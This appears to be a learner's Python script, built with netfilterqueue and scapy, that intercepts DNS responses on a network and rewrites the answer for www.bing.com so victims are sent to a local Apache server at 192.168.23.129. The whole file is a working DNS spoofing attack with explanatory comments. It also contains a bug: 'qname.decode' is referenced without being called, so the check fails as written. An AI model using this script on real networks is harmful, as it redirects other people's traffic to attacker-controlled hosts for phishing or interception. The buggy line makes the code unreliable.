#!/usr/bin/env python
import netfilterqueue
import scapy.all as scapy

def process_packet(packet):
    scapy_packet = scapy.IP(packet.get_payload()) # WHY CONVERT INTO SCAPY_PACKET?
    if scapy_packet.haslayer(scapy.DNSRR):
        qname = scapy_packet[scapy.DNSQR].qname
        if "www.bing.com" in qname.decode:
            print("[+] Spoofing target")
            answer = scapy.DNSRR(rrname = qname, rdata = "192.168.23.129") # apache2 hosted on my local machine
            scapy_packet[scapy.DNS].an = answer
            scapy_packet[scapy.DNS].ancount = 1

            del scapy_packet[scapy.IP].len
            del scapy_packet[scapy.IP].chksum
            del scapy_packet[scapy.UDP].chksum
            del scapy_packet[scapy.UDP].len

            packet.set_payload(bytes(scapy_packet)) # Used bytes instead of str for python3

    packet.accept()


queue = netfilterqueue.NetfilterQueue()
queue.bind(0, process_packet)
queue.run()


#Algorithm
#     Check for DNS response
#     Create spoofed answer
#     modify scapy_packet in DNSRR
#     del chksum, len in IP, UDP. We will regenrated